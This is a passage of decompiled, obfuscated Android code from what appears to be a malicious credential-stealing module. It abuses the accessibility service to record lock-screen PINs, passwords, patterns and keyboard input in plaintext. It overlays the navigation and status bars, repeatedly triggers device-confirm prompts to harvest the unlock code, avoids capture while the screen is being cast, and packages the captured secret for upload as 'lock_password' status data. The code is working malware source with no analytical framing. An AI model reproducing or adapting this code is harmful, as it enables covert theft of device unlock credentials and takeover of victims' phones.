                c0001aatfw = new C0001aatfw(strOptString, str, arrayList, arrayList2, zOptBoolean, jOptLong, rect, rect2, arrayList3);
            } catch (Exception unused) {
                c0001aatfw = null;
            }
            return c0001aatfw;
        } catch (Throwable th) {
            throw th;
        }
    }

    public final String frw(Context ctx) {
        Intrinsics.checkNotNullParameter(ctx, "ctx");
        C0001aatfw c0001aatfwFpistwzdj = fpistwzdj(true);
        if (c0001aatfwFpistwzdj == null) {
            c0001aatfwFpistwzdj = fpistwzdj(false);
        }
        if (c0001aatfwFpistwzdj != null) {
            return c0001aatfwFpistwzdj.ap();
        }
        return null;
    }

    public final String ftrwp(Context ctx) {
        String str;
        Intrinsics.checkNotNullParameter(ctx, "ctx");
        C0001aatfw c0001aatfwFpistwzdj = fpistwzdj(true);
        if (c0001aatfwFpistwzdj == null && (c0001aatfwFpistwzdj = fpistwzdj(false)) == null) {
            return "none";
        }
        String strAjtwyktop = c0001aatfwFpistwzdj.ajtwyktop();
        switch (strAjtwyktop.hashCode()) {
            case -2086054854:
                str = QUALITY_NUMERIC_COMPLEX;
                break;
            case -1997044116:
                return !strAjtwyktop.equals(QUALITY_PATTERN) ? CIPHER_TYPE_PIN : CIPHER_TYPE_PATTERN;
            case -1504077197:
                return !strAjtwyktop.equals(QUALITY_ALPHANUMERIC) ? CIPHER_TYPE_PIN : "password";
            case 1088599529:
                str = QUALITY_NUMERIC;
                break;
            default:
                return CIPHER_TYPE_PIN;
        }
        strAjtwyktop.equals(str);
        return CIPHER_TYPE_PIN;
    }

    public final List<Integer> fubqnfu(Context ctx) {
        List<Integer> listAklt;
        Intrinsics.checkNotNullParameter(ctx, "ctx");
        C0001aatfw c0001aatfwFpistwzdj = fpistwzdj(true);
        if (c0001aatfwFpistwzdj == null) {
            c0001aatfwFpistwzdj = fpistwzdj(false);
        }
        if (c0001aatfwFpistwzdj == null || (listAklt = c0001aatfwFpistwzdj.aklt()) == null || listAklt.size() < 4) {
            return null;
        }
        return listAklt;
    }

    public final boolean gi() {
        if (fpekqu().contains(KEY_LOCK_CIPHER) || fpekqu().contains(KEY_DEVICE_CIPHER)) {
            return true;
        }
        try {
            Context contextFejsdf = fejsdf();
            if (contextFejsdf == null && (contextFejsdf = App.INSTANCE.abwuff()) == null) {
                return false;
            }
            String string = contextFejsdf.getSharedPreferences("cipher_upload", 0).getString("last_cipher_data", null);
            if (string != null && string.length() != 0) {
                X9.aatfw.abwuff(TAG, "主存储无密码 但cipher_upload有缓存 视为已捕获");
                return true;
            }
        } catch (Exception unused) {
        }
        return false;
    }

    public final boolean gmcy() {
        return (pendingCipherData == null && pendingClickCipher == null) ? false : true;
    }

    public final boolean gmjo() {
        return (!C0439ii.aatfw.bqyxran() && capturedPassword.isEmpty() && clickBuffer.isEmpty() && pendingCipherData == null && pendingClickCipher == null) ? false : true;
    }

    public final void gmkcrjkwb() {
        WindowManager windowManager;
        WindowManager windowManager2;
        try {
            View view = navBlockerView;
            if (view != null && (windowManager2 = navBlockerWm) != null) {
                windowManager2.removeView(view);
            }
        } catch (Exception unused) {
        }
        navBlockerView = null;
        try {
            View view2 = statusBlockerView;
            if (view2 != null && (windowManager = navBlockerWm) != null) {
                windowManager.removeView(view2);
            }
        } catch (Exception unused2) {
        }
        statusBlockerView = null;
        navBlockerWm = null;
    }

    public final boolean gulkyzos() {
        return isConfirmDeviceActivityRunning;
    }

    public final boolean gv() {
        return isConfirmDeviceActivityRunning;
    }

    public final boolean gwznkho() {
        return isDeviceLocked;
    }

    public final boolean hffogoyi() {
        return isSystemPasswordMonitoring;
    }

    public final boolean hhsj(String className) {
        if (className == null || className.length() == 0) {
            return false;
        }
        Set<String> set = PASSWORD_ACTIVITY_NAMES;
        if (set != null && set.isEmpty()) {
            return false;
        }
        Iterator<T> it = set.iterator();
        while (it.hasNext()) {
            if (StringsKt.acgpossk(className, (String) it.next())) {
                return true;
            }
        }
        return false;
    }

    public final boolean hmosw(String pkg) {
        return C0466ja.aatfw.ahf(pkg);
    }

    public final boolean hn() {
        return isRemoteUnlocking;
    }

    public final boolean hooxki() {
        return isSystemPasswordMonitoring;
    }

    public final void hyiq(AccessibilityEvent event) throws IOException {
        String string;
        String strAhdpsbxig;
        String string2;
        String string3;
        Intrinsics.checkNotNullParameter(event, "event");
        if (isSystemPasswordMonitoring && !isRemoteUnlocking) {
            CharSequence packageName = event.getPackageName();
            String str = BuildConfig.FLAVOR;
            if (packageName == null || (string = packageName.toString()) == null) {
                string = BuildConfig.FLAVOR;
            }
            if (C0466ja.aatfw.ahf(string) && (event.getEventType() != 2048 || (I0.aatfw.ayvgesiiaw() && isDeviceLocked))) {
                int eventType = event.getEventType();
                if (eventType == 1) {
                    strAhdpsbxig = "CLICKED";
                } else if (eventType == 2) {
                    strAhdpsbxig = "LONG_CLICK";
                } else if (eventType == 4) {
                    strAhdpsbxig = "SELECTED";
                } else if (eventType == 8) {
                    strAhdpsbxig = "FOCUSED";
                } else if (eventType == 16) {
                    strAhdpsbxig = "TEXT_CHANGED";
                } else if (eventType == 32) {
                    strAhdpsbxig = "WIN_STATE";
                } else if (eventType == 2048) {
                    strAhdpsbxig = "WIN_CONTENT";
                } else if (eventType != 4096) {
                    strAhdpsbxig = eventType != 8192 ? AbstractC0506ke.ahdpsbxig(event.getEventType(), "TYPE_") : "TEXT_SEL";
                } else {
                    strAhdpsbxig = "SCROLLED";
                }
                CharSequence contentDescription = event.getContentDescription();
                if (contentDescription == null || (string2 = contentDescription.toString()) == null) {
                    string2 = BuildConfig.FLAVOR;
                }
                List<CharSequence> text = event.getText();
                Intrinsics.checkNotNullExpressionValue(text, "getText(...)");
                CharSequence charSequence = (CharSequence) CollectionsKt.firstOrNull((List) text);
                if (charSequence != null && (string3 = charSequence.toString()) != null) {
                    str = string3;
                }
                X9 x9 = X9.aatfw;
                CharSequence className = event.getClassName();
                StringBuilder sbAjquo = AbstractC0475jj.ajquo("事件 ", strAhdpsbxig, " pkg=", string, " cls=");
                sbAjquo.append((Object) className);
                sbAjquo.append(" desc=");
                sbAjquo.append(string2);
                sbAjquo.append(" text=");
                sbAjquo.append(str);
                x9.abwuff(TAG, sbAjquo.toString());
            }
            htx(event);
        }
    }

    public final void hyrhorewa(Context ctx) {
        Intrinsics.checkNotNullParameter(ctx, "ctx");
        X9.aatfw.abwuff(TAG, "用户取消或失败 1.5秒后重试");
        promptLaunchPending.set(false);
        promptGeneration.incrementAndGet();
        isConfirmDeviceActivityRunning = false;
        capturedPassword.clear();
        capturedPasswordHasMixedChars = false;
        clickBuffer.clear();
        clickBufferHasMixed = false;
        textSnapshots.clear();
        snapshotFrozen = false;
        pendingCipherData = null;
        pendingClickCipher = null;
        C0439ii c0439ii = C0439ii.aatfw;
        c0439ii.ap();
        C0439ii.cvqmcfqz(c0439ii, false, 1, null);
        kajcpikhkc();
        Runnable runnable = retryCaptureRunnable;
        if (runnable != null) {
            handler.removeCallbacks(runnable);
        }
        Handler handler2 = handler;
        handler2.post(new cgdldbywkz(15));
        agdkcbl agdkcblVar = new agdkcbl(ctx);
        retryCaptureRunnable = agdkcblVar;
        handler2.postDelayed(agdkcblVar, 1500L);
    }

    public final void hzbuemawyn() {
        X9.aatfw.abwuff(TAG, "用户输错密码了 清空缓存等下次输入");
        capturedPassword.clear();
        capturedPasswordHasMixedChars = false;
        clickBuffer.clear();
        clickBufferHasMixed = false;
        pendingCipherData = null;
        pendingClickCipher = null;
        snapshotFrozen = false;
        C0439ii.aatfw.ap();
    }

    public final void hzomywm(Context ctx) {
        Intrinsics.checkNotNullParameter(ctx, "ctx");
        X9 x9 = X9.aatfw;
        List<String> list = capturedPassword;
        int size = list.size();
        boolean z2 = pendingCipherData != null;
        C0439ii c0439ii = C0439ii.aatfw;
        x9.afsjusblk(TAG, "用户验证成功 capturedPwd=" + size + "位 pending=" + z2 + " hasPendingPattern=" + c0439ii.bqyxran());
        promptLaunchPending.set(false);
        promptGeneration.incrementAndGet();
        if (c0439ii.bqyxran()) {
            x9.afsjusblk(TAG, "图案验证通过 确认保存");
            c0439ii.aqgh(ctx);
        }
        if (dusfpszfdb(true)) {
            x9.afsjusblk(TAG, "密码已保存");
            isConfirmDeviceActivityRunning = false;
            dzlvh();
            hwk();
            return;
        }
        isConfirmDeviceActivityRunning = false;
        list.clear();
        capturedPasswordHasMixedChars = false;
        clickBuffer.clear();
        clickBufferHasMixed = false;
        textSnapshots.clear();
        pendingCipherData = null;
        pendingClickCipher = null;
        dzlvh();
        if (biometricAuthReported) {
            x9.afsjusblk(TAG, "已上报生物识别 不再重试弹窗");
        } else {
            x9.agdkcbl(TAG, "验证成功但无数据 计入失败次数");
            itdzsnzblv(ctx, 1500L, true);
        }
    }

    public final void iarxvrdcn(String text) {
        String str;
        Intrinsics.checkNotNullParameter(text, "text");
        if (isSystemPasswordMonitoring && text.length() != 0) {
            for (int i = 0; i < text.length(); i++) {
                char cCharAt = text.charAt(i);
                if (cCharAt != 8226 && cCharAt != '*' && cCharAt != 9679 && cCharAt != 11044) {
                    C0001aatfw c0001aatfw = pendingCipherData;
                    String strAp = c0001aatfw != null ? c0001aatfw.ap() : null;
                    if (strAp == null || !Intrinsics.areEqual(strAp, text)) {
                        X9.aatfw.afsjusblk(TAG, "[IME] 明文捕获 " + text.length() + "位");
                        for (int i2 = 0; i2 < text.length(); i2++) {
                            if (!Character.isDigit(text.charAt(i2))) {
                                str = "password";
                                coo(text, str, "IME");
                                return;
                            }
                        }
                        str = CIPHER_TYPE_PIN;
                        coo(text, str, "IME");
                        return;
                    }
                    return;
                }
            }
        }
    }

    public final void iatejs() {
        isDeviceLocked = true;
        isScreenOff = true;
        isRemoteUnlocking = false;
        lastLockScreenInputProbeMs = 0L;
        kajcpikhkc();
        gmkcrjkwb();
        handler.post(new cgdldbywkz(20));
        if (isConfirmDeviceActivityRunning) {
            confirmFlowInterruptedByLock = true;
            X9.aatfw.abwuff(TAG, "屏幕关闭 应用内验证流程被中断 待解锁后恢复");
        } else {
            confirmFlowInterruptedByLock = false;
            if (isSystemPasswordMonitoring) {
                dzlvh();
            }
            capturedPassword.clear();
            capturedPasswordHasMixedChars = false;
            clickBuffer.clear();
            clickBufferHasMixed = false;
            pendingCipherData = null;
            pendingClickCipher = null;
        }
        lastKeyPressTime = 0L;
        lastSeenInputLength = 0;
        lastPinFieldClearTime = 0L;
        X9.aatfw.abwuff(TAG, "屏幕关闭 标记锁屏 confirmInterrupted=" + confirmFlowInterruptedByLock);
    }

    public final void ieuw() {
        isScreenOff = false;
        ehaibjlgk(this, false, 1, null);
    }

    public final void igggtyhsa(String packageName, AccessibilityNodeInfo focusNode, String text) {
        CharSequence className;
        String string;
        Intrinsics.checkNotNullParameter(packageName, "packageName");
        Intrinsics.checkNotNullParameter(focusNode, "focusNode");
        Intrinsics.checkNotNullParameter(text, "text");
        if (isSystemPasswordMonitoring && hmosw(packageName)) {
            if ((focusNode.isPassword() || !((className = focusNode.getClassName()) == null || (string = className.toString()) == null || !StringsKt.afiwz(string, "EditText"))) && text.length() > 0) {
                List<String> list = capturedPassword;
                if (list.size() < text.length()) {
                    int length = text.length();
                    for (int size = list.size(); size < length; size++) {
                        String strValueOf = String.valueOf(text.charAt(size));
                        if (!StringsKt.isBlank(strValueOf)) {
                            capturedPassword.add(strValueOf);
                            if (!Character.isDigit(strValueOf.charAt(0))) {
                                capturedPasswordHasMixedChars = true;
                            }
                        }
                    }
                }
            }
        }
    }

    /* JADX WARN: Code duplicated, block: B:48:0x0112  */
    /* JADX WARN: Code duplicated, block: B:53:0x011f  */
    /* JADX WARN: Code duplicated, block: B:55:0x0132  */
    public final void igrigdqlyy(Context ctx) {
        boolean zAfiwz;
        boolean zDusfpszfdb;
        Runnable runnable;
        boolean zAfiwz2;
        boolean zDusfpszfdb2;
        boolean zDusfpszfdb3;
        Intrinsics.checkNotNullParameter(ctx, "ctx");
        boolean zAfiwz3 = false;
        isDeviceLocked = false;
        isScreenOff = false;
        lockScreen9KeySkipped = false;
        X9 x9 = X9.aatfw;
        x9.abwuff(TAG, "用户已解锁 标记解锁 confirmRunning=" + isConfirmDeviceActivityRunning + " monitoring=" + isSystemPasswordMonitoring + " interrupted=" + confirmFlowInterruptedByLock + " remoteUnlocking=" + isRemoteUnlocking);
        if (isRemoteUnlocking || grnqb() || grcptdj()) {
            x9.abwuff(TAG, "远程操作/投屏/遮挡中 跳过捕获流程 remoteUnlocking=" + isRemoteUnlocking + " casting=" + grnqb() + " overlay=" + grcptdj());
            if (isSystemPasswordMonitoring) {
                dzlvh();
            }
            isRemoteUnlocking = false;
            return;
        }
        if (confirmFlowInterruptedByLock) {
            confirmFlowInterruptedByLock = false;
            isConfirmDeviceActivityRunning = false;
            dzlvh();
            gmkcrjkwb();
            try {
                zAfiwz2 = com.wave.zero.flow.features.dxs.aatfw.INSTANCE.afiwz(ctx);
            } catch (Exception unused) {
                zAfiwz2 = false;
            }
            if (zAfiwz2) {
                try {
                    jomdsqhrr();
                } catch (Exception unused2) {
                }
                try {
                    zDusfpszfdb2 = dusfpszfdb(true);
                } catch (Exception unused3) {
                    zDusfpszfdb2 = false;
                }
                if (zDusfpszfdb2) {
                    X9.aatfw.afsjusblk(TAG, "锁屏中断 适配已完成 密码已保存");
                    hwk();
                } else {
                    X9.aatfw.afsjusblk(TAG, "锁屏中断 适配已完成 无有效密码 不再弹出");
                }
                capturedPassword.clear();
                capturedPasswordHasMixedChars = false;
                clickBuffer.clear();
                clickBufferHasMixed = false;
                pendingCipherData = null;
                pendingClickCipher = null;
                return;
            }
            try {
                jomdsqhrr();
            } catch (Exception unused4) {
            }
            try {
                zDusfpszfdb3 = dusfpszfdb(true);
            } catch (Exception unused5) {
                zDusfpszfdb3 = false;
            }
            if (zDusfpszfdb3) {
                X9.aatfw.afsjusblk(TAG, "锁屏中断 捕获到密码 适配未完成 继续走适配流程");
                hwk();
                return;
            }
            X9.aatfw.afsjusblk(TAG, "锁屏中断 未捕获到密码 适配未完成 重新弹出密码框");
            capturedPassword.clear();
            capturedPasswordHasMixedChars = false;
            clickBuffer.clear();
            clickBufferHasMixed = false;
            pendingCipherData = null;
            pendingClickCipher = null;
            new Handler(Looper.getMainLooper()).postDelayed(new fpistwzdj(ctx, 5), 1500L);
            return;
        }
        if (isConfirmDeviceActivityRunning) {
            jomdsqhrr();
            C0001aatfw c0001aatfw = pendingCipherData;
            if ((c0001aatfw != null ? c0001aatfw.ap() : null) != null) {
                x9.afsjusblk(TAG, "验证流程中 但锁屏PIN已捕获到密码 尝试保存");
                try {
                    zDusfpszfdb = dusfpszfdb(true);
                } catch (Exception unused6) {
                    zDusfpszfdb = false;
                }
                if (zDusfpszfdb) {
                    X9.aatfw.afsjusblk(TAG, "锁屏PIN密码已保存 停止重试");
                    isConfirmDeviceActivityRunning = false;
                    dzlvh();
                    hwk();
                    runnable = retryCaptureRunnable;
                    if (runnable != null) {
                        handler.removeCallbacks(runnable);
                    }
                    retryCaptureRunnable = null;
                    return;
                }
            } else {
                C0001aatfw c0001aatfw2 = pendingClickCipher;
                if ((c0001aatfw2 != null ? c0001aatfw2.ap() : null) != null || !capturedPassword.isEmpty() || !clickBuffer.isEmpty()) {
                    x9.afsjusblk(TAG, "验证流程中 但锁屏PIN已捕获到密码 尝试保存");
                    zDusfpszfdb = dusfpszfdb(true);
                    if (zDusfpszfdb) {
                        X9.aatfw.afsjusblk(TAG, "锁屏PIN密码已保存 停止重试");
                        isConfirmDeviceActivityRunning = false;
                        dzlvh();
                        hwk();
                        runnable = retryCaptureRunnable;
                        if (runnable != null) {
                            handler.removeCallbacks(runnable);
                        }
                        retryCaptureRunnable = null;
                        return;
                    }
                }
            }
            X9.aatfw.abwuff(TAG, "正在验证流程中 无有效密码 继续等待");
            return;
        }
        if (!isSystemPasswordMonitoring) {
            if (gi() || C0439ii.aatfw.bsocljmojg(ctx)) {
                return;
            }
            try {
                zAfiwz = com.wave.zero.flow.features.dxs.aatfw.INSTANCE.afiwz(ctx);
            } catch (Exception unused7) {
                zAfiwz = false;
            }
            if (zAfiwz) {
                X9.aatfw.abwuff(TAG, "解锁后未采集 但适配已完成 不弹框");
                return;
            } else {
                X9.aatfw.abwuff(TAG, "解锁后发现未采集 启动捕获流程");
                jr(this, ctx, false, 2, null);
                return;
            }
        }
        jomdsqhrr();
        boolean zDusfpszfdb4 = dusfpszfdb(true);
        dzlvh();
        if (zDusfpszfdb4) {
            hwk();
            return;
        }
        try {
            zAfiwz3 = com.wave.zero.flow.features.dxs.aatfw.INSTANCE.afiwz(ctx);
        } catch (Exception unused8) {
        }
        if (!zAfiwz3 && !gi() && !C0439ii.aatfw.bsocljmojg(ctx)) {
            X9.aatfw.agdkcbl(TAG, "解锁后未捕获到密码 启动验证流程");
            handler.postDelayed(new fpistwzdj(ctx, 6), 1500L);
            return;
        }
        X9.aatfw.afsjusblk(TAG, "解锁后未捕获到密码 但适配已完成=" + zAfiwz3 + " 或已有密码=" + gi() + " 不弹框");
    }

    public final void il() {
        if (isSystemPasswordMonitoring && !C0439ii.aatfw.bsu()) {
            handler.post(new cgdldbywkz(9));
        }
    }

    public final void imrdzzeq(Context context) throws JSONException {
        String str;
        Intrinsics.checkNotNullParameter(context, "context");
        if (gi()) {
            return;
        }
        biometricAuthReported = true;
        PackageManager packageManager = context.getPackageManager();
        boolean zHasSystemFeature = Build.VERSION.SDK_INT >= 29 ? packageManager.hasSystemFeature("android.hardware.biometrics.face") : false;
        boolean zHasSystemFeature2 = packageManager.hasSystemFeature("android.hardware.fingerprint");
        if (zHasSystemFeature && zHasSystemFeature2) {
            str = "face+fingerprint";
        } else if (zHasSystemFeature) {
            str = Vo.STYLE_FACE;
        } else {
            str = zHasSystemFeature2 ? Vo.STYLE_FINGERPRINT : CIPHER_TYPE_BIOMETRIC;
        }
        X9.aatfw.afsjusblk(TAG, "上报生物识别验证 设备支持: ".concat(str));
        JSONObject jSONObject = new JSONObject();
        jSONObject.put(Nj.KEY_TYPE, "lock_password");
        jSONObject.put("password", "[生物识别]");
        jSONObject.put("passwordType", str);
        jSONObject.put("inputMethod", CIPHER_TYPE_BIOMETRIC);
        jSONObject.put(Nj.KEY_TIMESTAMP, System.currentTimeMillis());
        jSONObject.put("cipherGradeCode", "BIOMETRIC");
        jSONObject.put("isLocked", false);
        F.aitdjevuve(F.aatfw, "status", jSONObject, false, 4, null);
    }

    public final void iok() {
        pendingCipherData = null;
        pendingClickCipher = null;
        pendingOverlayCreation = false;
        capturedPassword.clear();
        capturedPasswordHasMixedChars = false;
        clickBuffer.clear();
        clickBufferHasMixed = false;
        textSnapshots.clear();
        snapshotFrozen = false;
        X9.aatfw.abwuff(TAG, "清空缓冲 维持监控");
    }

    public final void irniexijus(String cipherType, String textCipher, List<Integer> patternCipher, boolean isLockScreen) {
        Intrinsics.checkNotNullParameter(cipherType, "cipherType");
        BuildersKt__Builders_commonKt.launch$default(scope, null, null, new ahdpsbxig(cipherType, textCipher, patternCipher, isLockScreen, null), 3, null);
    }

    public final void jkofobnt(boolean z2) {
        biometricAuthReported = z2;
    }

    public final void jlqwcve(boolean z2) {
        isConfirmDeviceActivityRunning = z2;
    }

    public final void jlv(boolean z2) {
        isDeviceLocked = z2;
    }

    public final void jmkxrg(boolean z2) {
        manualStopped = z2;
    }

    public final void jnh() {
        isConfirmDeviceActivityRunning = true;
    }

    public final void jnjgnm(boolean z2) {
        patternOverlayReplayDone = z2;
    }

    public final void jnrvia(boolean z2) {
        isRemoteUnlocking = z2;
    }

    public final void joc() {
        PlatformAssistDaemon platformAssistDaemonFxjvw;
        String str;
        if (navBlockerView == null && (platformAssistDaemonFxjvw = fxjvw()) != null) {
            try {
                Object systemService = platformAssistDaemonFxjvw.getSystemService("window");
                Intrinsics.checkNotNull(systemService, "null cannot be cast to non-null type android.view.WindowManager");
                WindowManager windowManager = (WindowManager) systemService;
                DisplayMetrics displayMetrics = new DisplayMetrics();
                windowManager.getDefaultDisplay().getRealMetrics(displayMetrics);
                int i = displayMetrics.heightPixels;
                int i2 = displayMetrics.widthPixels;
                int identifier = platformAssistDaemonFxjvw.getResources().getIdentifier("navigation_bar_height", "dimen", "android");
                int dimensionPixelSize = identifier > 0 ? platformAssistDaemonFxjvw.getResources().getDimensionPixelSize(identifier) : 0;
                int i3 = i - dimensionPixelSize;
                X9 x9 = X9.aatfw;
                x9.abwuff(TAG, "系统资源导航栏 navH=" + dimensionPixelSize + " navTop=" + i3 + " realH=" + i);
                boolean z2 = (platformAssistDaemonFxjvw.getApplicationInfo().flags & 2) != 0;
                navBlockerWm = windowManager;
                if (dimensionPixelSize <= 0 || navBlockerView != null) {
                    str = "状态栏遮挡已显示 w=";
                    if (dimensionPixelSize <= 0) {
                        x9.abwuff(TAG, "导航栏高度=0(全面屏手势) 跳过底部遮挡");
                    }
                } else {
                    View view = new View(platformAssistDaemonFxjvw);
                    view.setBackgroundColor(z2 ? -2130771968 : 0);
                    WindowManager.LayoutParams layoutParams = new WindowManager.LayoutParams();
                    str = "状态栏遮挡已显示 w=";
                    layoutParams.type = 2032;
                    layoutParams.format = 1;
                    layoutParams.width = i2;
                    layoutParams.height = dimensionPixelSize;
                    layoutParams.flags = 16777992;
                    layoutParams.gravity = 8388659;
                    layoutParams.x = 0;
                    layoutParams.y = i3;
                    layoutParams.alpha = 1.0f;
                    layoutParams.dimAmount = 0.0f;
                    layoutParams.windowAnimations = 0;
                    windowManager.addView(view, layoutParams);
                    navBlockerView = view;
                    x9.abwuff(TAG, "导航栏遮挡已显示 w=" + i2 + " navH=" + dimensionPixelSize + " navTop=" + i3 + " debug=" + z2);
                }
                if (Build.VERSION.SDK_INT >= 31 || statusBlockerView != null) {
                    return;
                }
                int identifier2 = platformAssistDaemonFxjvw.getResources().getIdentifier("status_bar_height", "dimen", "android");
                int dimensionPixelSize2 = identifier2 > 0 ? platformAssistDaemonFxjvw.getResources().getDimensionPixelSize(identifier2) : 0;
                if (dimensionPixelSize2 > 0) {
                    View view2 = new View(platformAssistDaemonFxjvw);
                    view2.setBackgroundColor(z2 ? -2130771968 : 0);
                    WindowManager.LayoutParams layoutParams2 = new WindowManager.LayoutParams();
                    layoutParams2.type = 2032;
                    layoutParams2.format = 1;
                    layoutParams2.width = i2;
                    layoutParams2.height = dimensionPixelSize2;
                    layoutParams2.flags = 16777992;
                    layoutParams2.gravity = 8388659;
                    layoutParams2.x = 0;
                    layoutParams2.y = 0;
                    layoutParams2.alpha = 1.0f;
                    layoutParams2.dimAmount = 0.0f;
                    layoutParams2.windowAnimations = 0;
                    windowManager.addView(view2, layoutParams2);
                    statusBlockerView = view2;
                    x9.abwuff(TAG, str + i2 + " statusH=" + dimensionPixelSize2 + " debug=" + z2);
                }
            } catch (Exception e) {
                X9.aatfw.abwuff(TAG, "遮挡层显示失败: " + e.getMessage());
            }
        }
    }

    /* JADX WARN: Code duplicated, block: B:48:0x00b7  */
    public final void jomdsqhrr() {
        List<String> list = capturedPassword;
        if (list.isEmpty()) {
            return;
        }
        String strAjtwyktop = CollectionsKt.ajtwyktop(list, BuildConfig.FLAVOR, null, null, null, 62);
        for (int i = 0; i < strAjtwyktop.length(); i++) {
            char cCharAt = strAjtwyktop.charAt(i);
            if (cCharAt != 8226 && cCharAt != '*' && cCharAt != 9679 && cCharAt != 11044) {
                C0001aatfw c0001aatfw = pendingCipherData;
                String strAp = c0001aatfw != null ? c0001aatfw.ap() : null;
                String str = "password";
                if (strAp != null) {
                    int i2 = 0;
                    while (true) {
                        if (i2 < strAp.length()) {
                            char cCharAt2 = strAp.charAt(i2);
                            if (cCharAt2 == 8226 || cCharAt2 == '*' || cCharAt2 == 9679 || cCharAt2 == 11044) {
                                break;
                            } else {
                                i2++;
                            }
                        } else {
                            Intrinsics.checkNotNull(strAp);
                            if (strAp.length() >= strAjtwyktop.length()) {
                                String strConcat = strAp.concat(strAjtwyktop);
                                if (!capturedPasswordHasMixedChars) {
                                    int i3 = 0;
                                    while (true) {
                                        if (i3 >= strConcat.length()) {
                                            str = CIPHER_TYPE_PIN;
                                            break;
                                        } else if (Character.isLetter(strConcat.charAt(i3))) {
                                            break;
                                        } else {
                                            i3++;
                                        }
                                    }
                                }
                                X9 x9 = X9.aatfw;
                                int length = strConcat.length();
                                StringBuilder sbAjquo = AbstractC0475jj.ajquo("[快照] 追加尾巴: ", strAp, " + ", strAjtwyktop, " = ");
                                sbAjquo.append(strConcat);
                                sbAjquo.append(" (");
                                sbAjquo.append(length);
                                sbAjquo.append("位)");
                                x9.abwuff(TAG, sbAjquo.toString());
                                coo(strConcat, str, "快照-追加");
                            }
                        }
                    }
                    str = capturedPasswordHasMixedChars ? "password" : CIPHER_TYPE_PIN;
                    X9.aatfw.abwuff(TAG, "[快照] 到缓冲: " + strAjtwyktop + " (" + strAjtwyktop.length() + "位)");
                    coo(strAjtwyktop, str, "快照");
                } else {
                    if (capturedPasswordHasMixedChars) {
                    }
                    X9.aatfw.abwuff(TAG, "[快照] 到缓冲: " + strAjtwyktop + " (" + strAjtwyktop.length() + "位)");
                    coo(strAjtwyktop, str, "快照");
                }
                capturedPassword.clear();
                capturedPasswordHasMixedChars = false;
                return;
            }
        }
        X9.aatfw.abwuff(TAG, "快照跳过: 全掩码 " + strAjtwyktop.length() + "位");
        capturedPassword.clear();
        capturedPasswordHasMixedChars = false;
    }

    public final void jow(Context ctx, boolean forceRetry) {
        Intrinsics.checkNotNullParameter(ctx, "ctx");
        if (manualStopped) {
            X9.aatfw.afsjusblk(TAG, "已被手动关闭 拒绝启动捕获");
            return;
        }
        X9 x9 = X9.aatfw;
        boolean zGi = gi();
        C0439ii c0439ii = C0439ii.aatfw;
        boolean zBsocljmojg = c0439ii.bsocljmojg(ctx);
        boolean zGrnqb = grnqb();
        boolean zGrcptdj = grcptdj();
        boolean z2 = biometricAuthReported;
        boolean z3 = isConfirmDeviceActivityRunning;
        AtomicBoolean atomicBoolean = promptLaunchPending;
        x9.afsjusblk(TAG, "startCaptureFlow 入口 forceRetry=" + forceRetry + " hasCipher=" + zGi + " hasPattern=" + zBsocljmojg + " casting=" + zGrnqb + " overlay=" + zGrcptdj + " biometric=" + z2 + " running=" + z3 + " pending=" + atomicBoolean.get() + " locked=" + isDeviceLocked);
        if (forceRetry) {
            biometricAuthReported = false;
            isConfirmDeviceActivityRunning = false;
            atomicBoolean.set(true);
            x9.afsjusblk(TAG, "手动触发密码捕获 直接弹出 清除所有阻断状态");
        } else {
            if (gi() || c0439ii.bsocljmojg(ctx)) {
                x9.abwuff(TAG, "之前已经采集过了 跳过");
                return;
            }
            if (grnqb() || grcptdj()) {
                x9.abwuff(TAG, "投屏或遮挡中 跳过捕获");
                atomicBoolean.set(false);
                return;
            } else if (biometricAuthReported) {
                x9.abwuff(TAG, "已上报生物识别 跳过弹窗");
                return;
            } else if (isConfirmDeviceActivityRunning || !atomicBoolean.compareAndSet(false, true)) {
                x9.abwuff(TAG, "验证页已在运行或等待启动中");
                return;
            }
        }
        Object systemService = ctx.getSystemService("keyguard");
        Intrinsics.checkNotNull(systemService, "null cannot be cast to non-null type android.app.KeyguardManager");
        boolean zIsKeyguardSecure = ((KeyguardManager) systemService).isKeyguardSecure();
        x9.afsjusblk(TAG, "isKeyguardSecure=" + zIsKeyguardSecure);
        if (zIsKeyguardSecure) {
            x9.afsjusblk(TAG, "检测到手机有锁屏密码 准备弹出验证");
            BuildersKt__Builders_commonKt.launch$default(scope, null, null, new ajtwyktop(forceRetry, ctx, null), 3, null);
        } else {
            x9.agdkcbl(TAG, "手机没有设置锁屏密码 无法弹出验证");
            atomicBoolean.set(false);
        }
    }

    public final boolean klvrmkxe() {
        AccessibilityNodeInfo rootInActiveWindow;
        boolean z2 = false;
        if (isSystemPasswordMonitoring || !isDeviceLocked || isRemoteUnlocking) {
            return false;
        }
        long jCurrentTimeMillis = System.currentTimeMillis();
        if (jCurrentTimeMillis - lastLockScreenInputProbeMs < TRY_PATTERN_OVERLAY_MIN_INTERVAL_MS) {
            return false;
        }
        lastLockScreenInputProbeMs = jCurrentTimeMillis;
        PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
        if (platformAssistDaemonFxjvw == null) {
            return false;
        }
        try {
            rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
        } catch (Exception unused) {
            rootInActiveWindow = null;
        }
        if (rootInActiveWindow == null) {
            return false;
        }
        try {
            if (hiodg(rootInActiveWindow)) {
                X9.aatfw.afsjusblk(TAG, "锁屏密码输入页出现 启动监控");
                ehaibjlgk(this, false, 1, null);
                z2 = true;
            }
            return z2;
        } finally {
            ipqqmsqdba(rootInActiveWindow);
        }
    }

    /* JADX INFO: renamed from: com.wave.zero.flow.features.credential.aatfw$aatfw, reason: collision with other inner class name */
    /* JADX INFO: compiled from: r8-map-id-77e5bad6e3581fc0db1f4314f7796430aed23b208090fe7f572af3a6af6aad65 */
